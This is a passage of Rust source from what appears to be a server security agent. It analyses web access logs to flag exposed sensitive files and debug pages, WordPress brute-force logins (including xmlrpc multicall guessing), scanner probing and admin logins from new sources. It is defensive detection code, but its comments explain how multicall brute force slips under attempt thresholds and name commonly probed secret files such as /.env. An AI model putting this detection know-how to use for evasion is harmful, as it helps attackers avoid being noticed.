                let file = if truncated || confirmed_stand_in { None } else { file };
                let real = handler || file.is_some();
                // 0.9.20: no file found on disk (or web root unknown) and the answer belongs to a confirmed catch-all: a hint only
                let stand = catch_all && !real;
                if stand {
                    self.catchall_note(r, &site_key, what, log, &mut out);
                }
                let sev = if real { "high" } else { "medium" };
                if !real && !self.roots.is_empty() {
                    self.note_fallback(r);
                    if !own_check {
                        self.probe(r); // not a real data leak: statistics only
                    }
                }
                if let Some(d) = placeholder_note {
                    out.push(Self::detection("web_sensitive_file_served", "info", "Sensitive file address answered with a possible placeholder", d, format!("{}|{}", r.vhost, r.path)));
                }
                if (real || self.roots.is_empty() && !stand) && self.once(&format!("sensitive|{}|{}{}", r.vhost, r.path, if partial { "|partial" } else { "" })) {
                    let mut d = format!("{what}\n");
                    // website: from the log (vhost_combined), otherwise from the configuration for the file's webroot
                    let site = if !r.vhost.is_empty() {
                        Some(r.vhost.clone())
                    } else {
                        file.as_ref().and_then(|(f, _)| self.site_for(f)).map(|n| format!("{n} (according to the web server configuration)"))
                    };
                    if let Some(s) = &site {
                        d.push_str(&format!("Website: {s}\n"));
                    }
                    match &file {
                        Some((f, sz)) => {
                            let dir = f.rsplit_once('/').map(|(d, _)| d).filter(|d| !d.is_empty()).unwrap_or("/");
                            d.push_str(&format!("File on the server: {f} ({sz} bytes)\nDirectory: {dir}\n"));
                        }
                        None if !handler => d.push_str("File on the server: not checked (web root unknown)\n"),
                        None => {}
                    }
                    d.push_str(&format!("Request: {} {} → {}, {} bytes served\n", r.method, r.path, r.status, r.size));
                    if partial {
                        let sz = file.as_ref().map_or(0, |f| f.1);
                        d.push_str(&format!("Only {} of {sz} bytes served – possibly an aborted download of the file\n", r.size));
                    }
                    if outside::probe_ip(&r.ip) {
                        d.push_str("The request comes from an address of the tyrosec exposure check\n");
                    }
                    if own_check {
                        d.push_str(&format!("Request of the tyrosec exposure check (User-Agent {}) – the file is really reachable from outside\n", r.ua));
                    }
                    d.push_str(&format!("From: {}\nLog: {log}", r.ip));
                    out.push(Self::detection(
                        "web_sensitive_file_served",
                        sev,
                        "Sensitive file served publicly",
                        d,
                        format!("{}|{}{}", r.vhost, r.path, if partial { "|partial" } else { "" }),
                    ));
                }
            }
        }
        // 3b. debug/administration tool answers a request (2xx, not the site's fallback page): reachable by anyone
        if ok && r.size > 0 && matches!(r.method.as_str(), "GET" | "HEAD" | "POST") && !self.is_fallback(r) {
            if let Some((what, sev)) = exposed_tool(&r.path) {
                if catch_all {
                    self.catchall_note(r, &site_key, what, log, &mut out);
                } else if self.once(&format!("tool|{}|{what}", r.vhost)) {
                    out.push(Self::detection(
                        "web_sensitive_file_served",
                        sev,
                        "Debug or administration page reachable from outside",
                        format!(
                            "{what}\nRequest: {} {} → {}, {} bytes served\n{}From: {}\nLog: {log}",
                            r.method,
                            r.path,
                            r.status,
                            r.size,
                            if own_check { format!("Request of the tyrosec exposure check (User-Agent {})\n", r.ua) } else { String::new() },
                            r.ip
                        ),
                        format!("{}|{what}", r.vhost),
                    ));
                }
            }
        }
        // Probing: attack patterns (any status – an attack answered with 200 is still an attack), scanner paths and
        // non-existent PHP files (4xx) count only for the statistics
        if let Some(kind) = attack {
            self.probe_attack(r, kind);
        } else if own_check {
            // exposure check of the central server (outside.rs): neither statistics nor measure evidence
        } else if (400..500).contains(&r.status) && sensitive(&r.path).is_none() && (scanner_path(&r.path) || (r.status == 404 && is_php(&r.path))) {
            self.probe(r);
        } else if (400..500).contains(&r.status) && sensitive(&r.path).is_some() {
            self.probe(r);
        } else if (300..400).contains(&r.status) && (sensitive(&r.path).is_some() || scanner_path(&r.path)) {
            // the site redirects everything unknown (www redirect, 404-to-home plugin): scanner paths still count –
            // otherwise such scans stay invisible
            self.probe(r);
        } else if ok && installer_path(&r.path) && matches!(r.method.as_str(), "GET" | "HEAD" | "POST") {
            // answered (2xx) call of a web installer: the central server checks whether the site is already installed
            self.probe_installer(r);
        }
        if !own_check {
            self.note_login_attempt(r);
        }
        // 4. WordPress login: POST wp-login.php → 302 = success, 200 = wrong password; xmlrpc = attempt.
        // Exception: the website also redirects other requests with an equally sized 302 response – then the login's 302
        // is not a login but the general redirect (counts as an attempt). WordPress itself redirects with an empty body
        // after a successful login.
        let lp = r.path.to_ascii_lowercase();
        // confirmation of a pending WordPress login: the dashboard is served to the same IP
        if r.status == 200 && r.method == "GET" && lp.contains("/wp-admin") && !lp.ends_with(".css") && !lp.ends_with(".js") {
            if let Some((t, e)) = self.pending_wp.remove(&r.ip) {
                if t.elapsed() <= WP_CONFIRM {
                    self.mark_legit(&r.ip);
                    if self.legit_login.len() >= 5000 {
                        // expired entries go first (they no longer count anyway)
                        self.legit_login.retain(|_, t| t.elapsed() < Duration::from_secs(3600));
                    }
                    if self.legit_login.len() < 5000 {
                        self.legit_login.insert(r.ip.clone(), Instant::now());
                    }
                    out.extend(self.logins.push(e).into_iter().map(Out::Login));
                } else {
                    self.unconfirmed(e, &mut out);
                }
            }
        }
        let wp_login = lp.ends_with("/wp-login.php") && r.method == "POST" && (r.query.is_empty() || r.query.contains("action=login"));
        let xmlrpc = lp.ends_with("/xmlrpc.php") && r.method == "POST"
            // 0.9.20 (review H5): not every POST to xmlrpc.php is a failed login (Jetpack, WordPress app, ManageWP/MainWP, pingback services share
            // addresses and call it all day). A failed login shows as a refusal (401/403) or as the big answer of a system.multicall with many
            // passwords (one fault entry each, see BF_XMLRPC_BIG); everything else is an ordinary call and counts for nothing here.
            && (matches!(r.status, 401 | 403) || (r.status == 200 && r.size >= BF_XMLRPC_BIG) || self.xmlrpc_fault(r));
        let site_key = if r.vhost.is_empty() { log.to_string() } else { r.vhost.clone() };
        if r.status == 302 && !wp_login && !lp.contains("/wp-admin") && r.size > 0 {
            if self.redirects.len() < 500 || self.redirects.contains_key(&site_key) {
                let v = self.redirects.entry(site_key.clone()).or_default();
                if !v.iter().any(|s| s.abs_diff(r.size) <= 64) {
                    if v.len() >= 8 {
                        v.remove(0);
                    }
                    v.push(r.size);
                }
            }
        }
        if r.method == "POST" && lp.ends_with("/xmlrpc.php") && r.status == 200 && !BF_XMLRPC_FAULT.contains(&r.size) && r.size < BF_XMLRPC_BIG {
            self.mark_legit(&r.ip); // another answer than the fault: this address does real calls
        }
        if wp_login || xmlrpc {
            let generic = r.size > 0 && self.redirects.get(&site_key).is_some_and(|v| v.iter().any(|s| s.abs_diff(r.size) <= 64));
            // WordPress answers a successful login with a redirect without body; a 302 with a rendered page (shop or
            // CMS redirecting every unknown address) is never a WordPress login – also right after an agent restart,
            // before `redirects` has learned the site's redirect size (27.11.2026: scanner on a site without WordPress
            // counted as successful login after the update)
            let success = wp_login && r.status == 302 && !generic && r.size <= 512;
            let e = LoginEvent {
                service: "wordpress".into(),
                success,
                user: if r.vhost.is_empty() { "?".into() } else { r.vhost.clone() },
                ip: r.ip.clone(),
                method: if xmlrpc { "xmlrpc".into() } else { "password".into() },
                count: 1,
                first_ts_ns: now_s() * 1_000_000_000,
                ..Default::default()
            };
            if success {
                // wait for /wp-admin (see `pending_wp`); a still pending older candidate of this IP counts as an attempt
                if self.pending_wp.len() < 1000 || self.pending_wp.contains_key(&r.ip) {
                    if let Some((_, old)) = self.pending_wp.insert(r.ip.clone(), (Instant::now(), e)) {
                        self.unconfirmed(old, &mut out);
                    }
                } else {
                    self.unconfirmed(e, &mut out);
                }
            } else {
                if (wp_login && (r.status == 200 || r.status == 302)) || xmlrpc {
                    out.extend(self.logins.push(e).into_iter().map(Out::Login));
                }
                self.note_fail(&r.ip);
            }
        }
        // 5. risky backend action (package C)
        if let Some((rule, sev, app, what)) = backend_action(r) {
            let fails = self.fails.get(&r.ip).filter(|(_, t)| t.elapsed() < Duration::from_secs(3600)).map(|(n, _)| *n).unwrap_or(0);
            let site_name = if r.vhost.is_empty() { log.to_string() } else { r.vhost.clone() };
            if self.once(&format!("backend|{rule}|{site_name}|{}|{what}", r.ip)) {
                let after_bf = fails >= 5;
                let mut d = format!("Application: {app}\nAction: {what}\nWebsite: {site_name}\nRequest: {} {}{} → {}\nFrom: {}", r.method, r.path,
                    if r.query.is_empty() { String::new() } else { format!("?{}", r.query) }, r.status, r.ip);
                if after_bf {
                    d.push_str(&format!("\nThis IP had {fails} failed logins in the last hour – a successful break-in after brute force?"));
                }
                // 0.9.21 (review H3): POSITIVE evidence for the centre - this source has been a regular administrator of this website (several
                // admin-only requests over at least 7 days). Without the line (learning phase, module off, state lost, scanner, ...) the centre
                // keeps the severity.
                if rule == "web_code_uploaded" && !after_bf && admin_sources::enabled() {
                    if let Some((days, n)) = {
                        let now = now_s();
                        self.admin.get_or_insert_with(|| admin_sources::AdminSources::open(admin_sources::state_file(), now)).evidence(&site_name, &r.ip, now)
                    } {
                        d.push_str(&format!("\nSource known: first seen {days} days ago, {n} admin requests"));
                    }
                }
                d.push_str(&format!("\nLog: {log}"));
                out.push(Self::detection(rule, if after_bf { "critical" } else { sev }, &format!("{app}: {what}{}", if site.is_empty() { String::new() } else { site.clone() }), d,
                    format!("{site_name}|{}|{what}", r.ip)));
            }
        }
        // 6. admin login from a source never seen on this website (0.9.21, customer case of 21.12.2026): the state is opened with the first
        // admin request; the first 7 days only learn
        if let Some(cls @ (app, class)) = admin_sources::endpoint_class(r).filter(|_| admin_sources::enabled()) {
            let now = now_s();
            let site_name = if r.vhost.is_empty() { log.to_string() } else { r.vhost.clone() };
            let a = self.admin.get_or_insert_with(|| admin_sources::AdminSources::open(admin_sources::state_file(), now));
            if let Some(n) = a.observe_req(&site_name, &r.ip, now, cls, r.size) {
                a.save(now, true);
                let d = format!("Application: {app}
Site: {}
Endpoint class: {class}
From: {}
Learning phase over: this website has been observed for {} days
Log: {log}", n.site, r.ip, n.learned_days);
                out.push(Self::detection("admin_login_new_source", "info", &format!("Signed-in session from a new source: {app} ({})", r.ip), d, format!("{}|{}", n.site, n.key)));
            } else if let Some(a) = self.admin.as_mut() {
                a.save(now, false);
            }
        }
        out
    }

    /// xmlrpc POST answered 200 with the size of a fault answer, from an address without any other kind of xmlrpc answer or confirmed login (review N6)
    fn xmlrpc_fault(&self, r: &Req) -> bool {
        r.status == 200 && BF_XMLRPC_FAULT.contains(&r.size) && !self.legit.get(&r.ip).is_some_and(|t| t.elapsed() < Duration::from_secs(3600))
    }

    fn mark_legit(&mut self, ip: &str) {
        if self.legit.len() >= 5000 {
            self.legit.retain(|_, t| t.elapsed() < Duration::from_secs(3600));
            if self.legit.len() >= 5000 {
                return;
            }
        }
        self.legit.insert(ip.to_string(), Instant::now());
    }

    /// unconfirmed WordPress login → attempt (failed)
    fn unconfirmed(&mut self, mut e: LoginEvent, out: &mut Vec<Out>) {
        e.success = false;
        let ip = e.ip.clone();
        out.extend(self.logins.push(e).into_iter().map(Out::Login));
        self.note_fail(&ip);
    }

    fn note_fail(&mut self, ip: &str) {
        if self.fails.len() >= 5000 {
            self.fails.retain(|_, (_, t)| t.elapsed() < Duration::from_secs(3600));
            if self.fails.len() >= 5000 {
                return;
            }
        }
        let e = self.fails.entry(ip.to_string()).or_insert((0, Instant::now()));
        if e.1.elapsed() >= Duration::from_secs(3600) {
            *e = (0, Instant::now());
        }
        e.0 += 1;
    }

    /// Catch-all check on the log alone, without own requests (0.9.20). Records a 200 answer to a probe address or to the home
    /// page and tells whether this answer belongs to a confirmed catch-all: at least `CATCHALL_VOTES` votes (different probe
    /// addresses, the home page counts two) within the hour for the same size (+-64 bytes) on the same website/log. A file
    /// of another size (a real .env, a real phpinfo) never matches. Memory: 500 websites x 6 clusters x 8 hashes.
    fn catchall_observe(&mut self, r: &Req, key: &str) -> bool {
        use std::hash::{Hash, Hasher};
        if r.status != 200 || r.size == 0 || r.size > CATCHALL_MAX_BYTES || !matches!(r.method.as_str(), "GET" | "HEAD" | "POST") {
            return false;
        }
        let home = r.method == "GET" && r.path == "/";
        let probe = probe_like(&r.path);
        if !probe && !home {
            return false;
        }
        if self.catchall.len() >= 500 && !self.catchall.contains_key(key) {
            self.catchall.retain(|_, v| v.iter().any(|c| c.last.elapsed() < CATCHALL_WINDOW));
            if self.catchall.len() >= 500 {
                return false;
            }
        }
        let mut h = std::collections::hash_map::DefaultHasher::new();
        r.path.to_ascii_lowercase().hash(&mut h);
        let h = h.finish();
        let v = self.catchall.entry(key.to_string()).or_default();
        v.retain(|c| c.last.elapsed() < CATCHALL_WINDOW);
        let i = match v.iter().position(|c| c.size.abs_diff(r.size) <= 64) {
            Some(i) => i,
            None => {
                if v.len() >= 6 {
                    v.remove(0);
                }
                v.push(CatchCluster { size: r.size, paths: Vec::new(), home: false, last: Instant::now() });
                v.len() - 1
            }
        };
        let c = &mut v[i];
        c.last = Instant::now();
        if home {
            c.home = true;
        } else if probe && !c.paths.contains(&h) && c.paths.len() < 8 {
            c.paths.push(h);
        }
        c.paths.len() + if c.home { 2 } else { 0 } >= CATCHALL_VOTES
    }

    /// Hint instead of an alarm: the application answers every address with the same page (once per hour and website)
    fn catchall_note(&mut self, r: &Req, key: &str, what: &str, log: &str, out: &mut Vec<Out>) {
        // 0.9.22 (F7): the hint is information about the website, not an event - once per day and website (was: hourly = ~20 open
        // hints per day on four servers). Bounded memory; a lost entry only means one more hint. Real findings are not affected.
        let daily = self.catchall_sent.get(key).is_some_and(|t| t.elapsed() < CATCHALL_HINT_EVERY);
        if !daily && self.once(&format!("catchall|{key}")) {
            if self.catchall_sent.len() >= 1000 {
                self.catchall_sent.retain(|_, t| t.elapsed() < CATCHALL_HINT_EVERY);
            }
            if self.catchall_sent.len() < 1000 {
                self.catchall_sent.insert(key.to_string(), Instant::now());
            }
            out.push(Self::detection(
                "web_sensitive_file_served",
                "info",
                "Application answers every address with HTTP 200 (catch-all)",
                format!(
                    "{what}\nRequest: {} {} → {}, {} bytes served – the same size as other probe addresses of this website; the answer is the application's fallback page, not the file\nHardening: let the application or web server answer unknown addresses (and /.env, /_profiler, /phpinfo.php, …) with 404\nFrom: {}\nLog: {log}",
                    r.method, r.path, r.status, r.size, r.ip
                ),
                format!("catchall|{key}"),
            ));
        }
    }

    fn note_fallback(&mut self, r: &Req) {
        if self.fallback.len() >= 500 && !self.fallback.contains_key(&r.vhost) {
            return;
        }
        let v = self.fallback.entry(r.vhost.clone()).or_default();
        if !v.iter().any(|s| s.abs_diff(r.size) <= 64) {
            if v.len() >= 8 {
                v.remove(0);
            }
            v.push(r.size);
        }
    }

    #[cfg(test)]
    pub(crate) fn is_fallback_for_test(&self, size: u64) -> bool {
        self.fallback.values().any(|v| v.iter().any(|s| s.abs_diff(size) <= 64))
    }

    /// Response size matches this website's fallback page (±64 bytes, e.g. changing CSRF token)
    fn is_fallback(&self, r: &Req) -> bool {
        self.fallback.get(&r.vhost).is_some_and(|v| v.iter().any(|s| s.abs_diff(r.size) <= 64))
    }

    fn probe(&mut self, r: &Req) {
        if self.probes.len() >= 5000 && !self.probes.contains_key(&r.ip) {
            return; // limit memory
        }
        let e = self.probes.entry(r.ip.clone()).or_default();
        e.n += 1;
        if e.paths.len() < 20 || e.paths.contains_key(&r.path) {
            e.paths.entry(r.path.chars().take(120).collect()).or_default().note(r, false);
        }
        if e.n == PROBES_URGENT {
            self.probes_urgent = true;
        }
    }

    /// Login brute force (0.9.17): `BF_MIN` weighted attempts of one IP on login addresses within `BF_WINDOW` → one mark
    /// `[attack:bruteforce] <address>` in the probing statistics (the central server turns it into an alarm, at most once
    /// an hour per IP; new rule: trial run first). The IP is then quiet for an hour.
    fn note_login_attempt(&mut self, r: &Req) {
        let Some(mut w) = login_attempt(r) else { return };
        // 0.9.21: a few `system.multicall` calls with several passwords each look like harmless answers of 600-8000 bytes one by one
        if let Some(mw) = self.xmlrpc_multi(r) {
            w = w.max(mw);
        }
        if !self.bf.contains_key(&r.ip) && self.bf.len() >= BF_MAX_IPS {
            self.bf.retain(|_, (t, _, done)| t.elapsed() < if *done { Duration::from_secs(3600) } else { BF_WINDOW });
            if self.bf.len() >= BF_MAX_IPS {
                return;
            }
        }
        let e = self.bf.entry(r.ip.clone()).or_insert_with(|| (Instant::now(), 0, false));
        if e.2 {
            if e.0.elapsed() < Duration::from_secs(3600) {
                return;
            }
            *e = (Instant::now(), 0, false);
        } else if e.0.elapsed() >= BF_WINDOW {
            *e = (Instant::now(), 0, false);
        }
        e.1 = e.1.saturating_add(w);
        if e.1 >= BF_MIN {
            *e = (Instant::now(), e.1, true);
            let n = e.1;
            self.probe_bruteforce(r, n);
        }
    }

    /// 0.9.21 (off by default, `web_xmlrpc_multicall` / `TYROSD_XMLRPC_MULTICALL=1`): `system.multicall` carries many passwords in ONE request, so
    /// a slow guesser stays far below the attempt threshold. The access log shows only an answer of 601-7999 bytes (HTTP 200); the same size
    /// is the answer of a legitimate `wp.getPosts` of Jetpack or a management tool. The rule therefore needs at least 5 such answers from one
    /// address within 10 minutes and exempts an address with a confirmed WordPress login, one that was refused with 401/403 in the window, and
    /// the user agents of the well-known management tools. It then counts like a burst of attempts (`BF_MIN`). Without the request body this stays an
    /// approximation - the switch stays off until the answer sizes of real multicalls have been measured in the lab (restpunkte 0.9.20, point 3).
    fn xmlrpc_multi(&mut self, r: &Req) -> Option<u32> {
        if !XMLRPC_MULTI.load(std::sync::atomic::Ordering::Relaxed) || r.method != "POST" || !r.path.to_ascii_lowercase().ends_with("/xmlrpc.php") {
            return None;
        }
        if !self.xml_multi.contains_key(&r.ip) && self.xml_multi.len() >= BF_MAX_IPS {
            self.xml_multi.retain(|_, (t, _, _)| t.elapsed() < Duration::from_secs(600));
            if self.xml_multi.len() >= BF_MAX_IPS {
                return None;
            }
        }
        let e = self.xml_multi.entry(r.ip.clone()).or_insert_with(|| (Instant::now(), 0, false));
        if e.0.elapsed() >= Duration::from_secs(600) {
            *e = (Instant::now(), 0, false);
        }
        if matches!(r.status, 401 | 403) {
            e.2 = true;
            return None;
        }
        if r.status != 200 || !(BF_XMLRPC_FAULT.end() + 1..BF_XMLRPC_BIG).contains(&r.size) {
            return None;
        }
        let ua = r.ua.to_ascii_lowercase();
        if ["jetpack", "wordpress/", "managewp", "infinitewp", "mainwp", "wp-cli", "wp-rocket", "wordpress.com"].iter().any(|k| ua.contains(k)) {
            return None;
        }
        if self.legit_login.get(&r.ip).is_some_and(|t| t.elapsed() < Duration::from_secs(3600)) {
            return None;
        }
        e.1 += 1;
        (e.1 >= 5 && !e.2).then_some(BF_MIN)
    }

    /// Mark for the statistics, kept even if the IP already has 20 paths (a path of a scanner makes room), not `sure`
    fn probe_bruteforce(&mut self, r: &Req, n: u32) {
        if self.probes.len() >= 5000 && !self.probes.contains_key(&r.ip) {
            return;
        }
        let key: String = format!("[attack:bruteforce] {}", r.path).chars().take(120).collect();
        let e = self.probes.entry(r.ip.clone()).or_default();
        e.n = e.n.saturating_add(n);
        if e.paths.len() >= 20 && !e.paths.contains_key(&key) {
            if let Some(k) = e.paths.iter().filter(|(_, s)| !s.inst && !s.bf).min_by_key(|(_, s)| s.n).map(|(k, _)| k.clone()) {
                e.paths.remove(&k);
            }
        }
        if e.paths.len() < 20 || e.paths.contains_key(&key) {
            let st = e.paths.entry(key).or_default();
            st.note(r, false);
            st.n = n;
            st.bf = true;
        }
        self.probes_urgent = true;
    }

    /// Answered request to a web installer: counted like probing, but the path is kept even if the IP already has 20 paths
    /// (the oldest, least frequent one makes room), marked `inst` (not `sure`: that would trigger the web-scanner measure)
    /// and the statistics go out soon
    fn probe_installer(&mut self, r: &Req) {
        if self.probes.len() >= 5000 && !self.probes.contains_key(&r.ip) {
            return;
        }
        let key: String = r.path.chars().take(120).collect();
        let e = self.probes.entry(r.ip.clone()).or_default();
        e.n += 1;
        if e.paths.len() >= 20 && !e.paths.contains_key(&key) {
            if let Some(k) = e.paths.iter().filter(|(_, s)| !s.inst).min_by_key(|(_, s)| s.n).map(|(k, _)| k.clone()) {
                e.paths.remove(&k);
            }
        }
        if e.paths.len() < 20 || e.paths.contains_key(&key) {
            let st = e.paths.entry(key).or_default();
            st.note(r, false);
            st.inst = true;
        }
        self.probes_urgent = true;
    }

    /// Attack attempt: counted like probing, path marked "[attack:<kind>] path?query" (the central server recognises the
    /// marker), statistics go out soon – at once for an unambiguous attempt (B8, `unambiguous_attack`)
    fn probe_attack(&mut self, r: &Req, kind: &str) {
        if self.probes.len() >= 5000 && !self.probes.contains_key(&r.ip) {
            return;
        }
        let sure = unambiguous_attack(r, kind);
        let q = if r.query.is_empty() { String::new() } else { format!("?{}", r.query) };
        let key: String = format!("[attack:{kind}] {}{q}", r.path).chars().take(120).collect();
        let e = self.probes.entry(r.ip.clone()).or_default();
        e.n += 1;
        e.sure += sure as u32;
        e.att = e.att.saturating_add(1);
        // an attack mark is never dropped because scanner paths already filled the 20 slots: the least frequent plain path makes room
        if e.paths.len() >= 20 && !e.paths.contains_key(&key) {
            if let Some(k) = e.paths.iter().filter(|(k, s)| !k.starts_with("[attack:") && !s.inst && !s.bf).min_by_key(|(_, s)| s.n).map(|(k, _)| k.clone()) {
                e.paths.remove(&k);
            }
        }
        if e.paths.len() < 20 || e.paths.contains_key(&key) {
            e.paths.entry(key).or_default().note(r, sure);
        }
        self.probes_urgent = true;
        self.probes_sure |= sure;
    }

    /// Statistics of the last 10 minutes (severity "info": the server does not raise an alarm from it).
    /// Per path: `[path, count, {"st": {status: count}, "b": [min, max bytes], "sure": true}]` (B7/B8, 0.9.15 – readers of
    /// older agents use the first two elements only); per IP `"sure"`: unambiguous attack attempts, `"att"`: all attack requests (m1_att, optional).
    fn probe_stats(&mut self, force: bool) -> Option<Out> {
        let since = self.probes_since.elapsed();
        let due = since >= Duration::from_secs(600) || (self.probes_urgent && since >= PROBES_EARLY) || (self.probes_sure && since >= PROBES_SURE);
        if self.probes.is_empty() || (!force && !due) {
            return None;
        }
        self.probes_urgent = false;
        self.probes_sure = false;
        let window = self.probes_since.elapsed().as_secs();
        self.probes_since = Instant::now();
        let mut ips: Vec<(String, Probe)> = std::mem::take(&mut self.probes).into_iter().collect();
        let total: u32 = ips.iter().map(|(_, p)| p.n).sum();
        ips.sort_by(|a, b| b.1.sure.cmp(&a.1.sure).then(b.1.n.cmp(&a.1.n)));
        let list: Vec<serde_json::Value> = ips
            .into_iter()
            .take(200)
            .map(|(ip, pr)| {
                let mut p: Vec<(String, PathStat)> = pr.paths.into_iter().collect();
                // unambiguous attempts first, so they are among the 8 paths sent
                // tie: an attack mark goes before plain scanner paths (HashMap order is random, equal counts used to decide by chance),
                // then by key so the result never depends on the hash order
                p.sort_by(|a, b| {
                    (b.1.inst, b.1.bf).cmp(&(a.1.inst, a.1.bf)).then(b.1.sure.cmp(&a.1.sure)).then(b.0.starts_with("[attack:").cmp(&a.0.starts_with("[attack:"))).then(b.1.n.cmp(&a.1.n)).then_with(|| a.0.cmp(&b.0))
                });
                let paths: Vec<serde_json::Value> = p.into_iter().take(8).map(|(k, s)| serde_json::json!([k, s.n, s.json()])).collect();
                let mut v = serde_json::json!({ "ip": ip, "n": pr.n, "paths": paths });
                if pr.sure > 0 {
                    v["sure"] = pr.sure.into();
                }
                // m1_att: number of all attack requests of this IP in the window (the central server never counts less than the marks)
                if pr.att > 0 {
                    v["att"] = pr.att.into();
                }
                // review H4: all requests of this address in the last hour and the ordinary ones among them (drive-by detection in the central server);
                // `n` above counts only the probing requests of this window
                if let Some((all, good)) = ip.parse::<std::net::IpAddr>().ok().and_then(|a| share::requests(&a)) {
                    v["req"] = all.into();
                    v["good"] = good.into();
                }
                // blocking plan S0: how the address was determined (omitted = TCP peer). "unknown_proxy": the peer is a proxy
                // that is not configured – the central server never blocks such an address
                if let Some(t) = clientip::noted(&ip).filter(|t| *t != clientip::Trust::Peer) {
                    v["trust"] = t.as_str().into();
                }
                v
            })
            .collect();
        clientip::reset_notes();
        let detail = serde_json::json!({ "window_s": window, "total": total, "ips": list }).to_string();
        Some(Self::detection("web_probes", "info", "Scanner probing", detail, format!("probes|{}", now_s())))
    }

    pub fn flush(&mut self, force: bool) -> Vec<Out> {
        let mut out = Vec::new();
        let expired: Vec<String> = self.pending_wp.iter().filter(|(_, (t, _))| force || t.elapsed() > WP_CONFIRM).map(|(k, _)| k.clone()).collect();
        for ip in expired {
            if let Some((_, e)) = self.pending_wp.remove(&ip) {
                self.unconfirmed(e, &mut out);
            }
        }
        out.extend(self.logins.flush(force).into_iter().map(Out::Login));
        out.extend(self.probe_stats(force));
        if let Some(a) = self.admin.as_mut() {
            a.save(now_s(), force);
        }
        out
    }

    /// Tests: use this state of the admin sources instead of the file
    pub fn set_admin_sources(&mut self, a: admin_sources::AdminSources) {
        self.admin = Some(a);
    }
}

/// Look up a URL path in the webroots → (file path, size). Only real files, no "..".
pub fn locate(roots: &[String], url_path: &str) -> Option<(String, u64)> {
    let rel = url_path.trim_start_matches('/');
    if rel.is_empty() || rel.split('/').any(|c| c == ".." || c == ".") {
        return None;
    }
    roots.iter().find_map(|r| {
        let p = std::path::Path::new(r).join(rel);
        let m = std::fs::metadata(&p).ok()?;
        (m.is_file() || m.is_dir()).then(|| (p.to_string_lossy().into_owned(), if m.is_file() { m.len() } else { 0 }))
    })
}

/// Webroots with domain(s) from nginx/Apache configuration and panel default paths → [(webroot, domains)].
pub fn docroots() -> Vec<(String, String)> {
    let mut files = Vec::new();
    for d in ["/etc/nginx/sites-enabled", "/etc/nginx/conf.d", "/etc/apache2/sites-enabled", "/etc/httpd/conf.d", "/etc/httpd/sites-enabled"] {
        if let Ok(rd) = std::fs::read_dir(d) {
            files.extend(rd.flatten().map(|e| e.path()));
        }
    }
    files.extend(["/etc/nginx/nginx.conf", "/etc/httpd/conf/httpd.conf", "/etc/apache2/apache2.conf"].map(std::path::PathBuf::from));
    let mut out: Vec<(String, String)> = Vec::new();
    for f in files.iter().take(500) {
        let Ok(s) = std::fs::read_to_string(f) else { continue };
        out.extend(parse_sites(&s));
    }
    // 0.9.14: web servers installed outside the standard paths (own build under /opt, /usr/local …): webroots and
    // domains from the configuration of the running server
    out.extend(servers::cached().sites);
    // Plesk: /var/www/vhosts/<domain>/httpdocs
    if let Ok(rd) = std::fs::read_dir("/var/www/vhosts") {
        for d in rd.flatten() {
            let dom = d.file_name().to_string_lossy().into_owned();
            out.push((d.path().join("httpdocs").to_string_lossy().into_owned(), if dom.contains('.') { dom } else { String::new() }));
        }
    }
    out.push(("/var/www/html".into(), String::new()));
    out.retain(|(p, _)| std::path::Path::new(p).is_dir());
    out.truncate(2000);
    let mut out = merge_same_roots(out);
    out.truncate(500);
    out
}

/// The same webroot several times (nginx and Apache serving the same directory, or several server blocks): ONE entry per webroot with
/// the names of all of them (0.9.21, B5: before, only the longest name list survived and the other vhost vanished from `apps[].vhosts`).
pub fn merge_same_roots(mut out: Vec<(String, String)>) -> Vec<(String, String)> {
    out.sort_by(|a, b| a.0.cmp(&b.0).then(b.1.len().cmp(&a.1.len())));
    let mut merged: Vec<(String, Vec<String>)> = Vec::new();
    for (root, doms) in out {
        let doms = doms.to_ascii_lowercase();
        let names = doms.split([',', ' ']).map(str::trim).filter(|x| !x.is_empty());
        match merged.last_mut().filter(|(r, _)| *r == root) {
            Some((_, v)) => {
                for n in names {
                    if v.len() < 10 && !v.iter().any(|x| x.eq_ignore_ascii_case(n)) {
                        v.push(n.to_string());
                    }
                }
            }
            None => merged.push((root, names.fold(Vec::new(), |mut v, n| {
                if v.len() < 10 && !v.iter().any(|x| x.eq_ignore_ascii_case(n)) {
                    v.push(n.to_string());
                }
                v
            }))),
        }
    }
    merged.into_iter().map(|(r, v)| (r, v.join(", "))).collect()
}

/// Only the webroots (for tests and simple callers)
pub fn parse_roots(conf: &str) -> Vec<String> {
    parse_sites(conf).into_iter().map(|(r, _)| r).collect()
}

/// Per `server { … }` (nginx) or `<VirtualHost>` (Apache): `root`/`DocumentRoot` with `server_name`/`ServerName`/`ServerAlias`.
/// Paths with variables and placeholder names (`_`, `localhost`) are skipped.
pub fn parse_sites(conf: &str) -> Vec<(String, String)> {
    fn flush(roots: &mut Vec<String>, names: &mut Vec<String>, out: &mut Vec<(String, String)>) {
        let n = names.join(", ");
        out.extend(roots.drain(..).map(|r| (r, n.clone())));
        names.clear();
    }
    let (mut out, mut roots, mut names) = (Vec::new(), Vec::new(), Vec::new());
    // 0.9.21 RC3: one-line blocks (`server { listen 80; server_name a.lab; root /x; }`) are read like the multi-line form: comments are cut,
    // then every `{`, `}` and `;` ends a statement (a `server {` opens a block, a directive is a line of its own)
    let norm = servers::statements(conf);
    for l in norm.lines() {
        let l = l.trim();
        if l.starts_with('#') {
            continue;
        }
        if l.starts_with("server {") || l == "server{" || l.starts_with("<VirtualHost") {
            flush(&mut roots, &mut names, &mut out);
            continue;
        }
        let clean = |v: &str| v.trim().trim_end_matches(';').trim().trim_matches('"').trim_matches('\'').trim_end_matches('/').to_string();
        if let Some(v) = l.strip_prefix("root ").or_else(|| l.strip_prefix("DocumentRoot ")) {
            let v = clean(v);
            if v.starts_with('/') && !v.contains('$') && !v.contains('%') {
                roots.push(v);
            }
        } else if let Some(v) = l.strip_prefix("server_name ").or_else(|| l.strip_prefix("ServerName ")).or_else(|| l.strip_prefix("ServerAlias ")) {
            for n in clean(v).split_whitespace() {
                let n = n.trim_matches('"').split(':').next().unwrap_or("");
                if n.contains('.') && !n.contains('$') && !names.iter().any(|x| x == n) && names.len() < 4 {
                    names.push(n.to_string());
                }
            }
        }
    }
    flush(&mut roots, &mut names, &mut out);
    out
}

/// Find access logs: default paths of the distributions and common panels.
pub fn discover() -> Vec<String> {
    let mut out = Vec::new();
    let mut add_dir = |dir: &str, pred: &dyn Fn(&str) -> bool| {
        if let Ok(rd) = std::fs::read_dir(dir) {
            for e in rd.flatten() {
                let n = e.file_name().to_string_lossy().to_string();
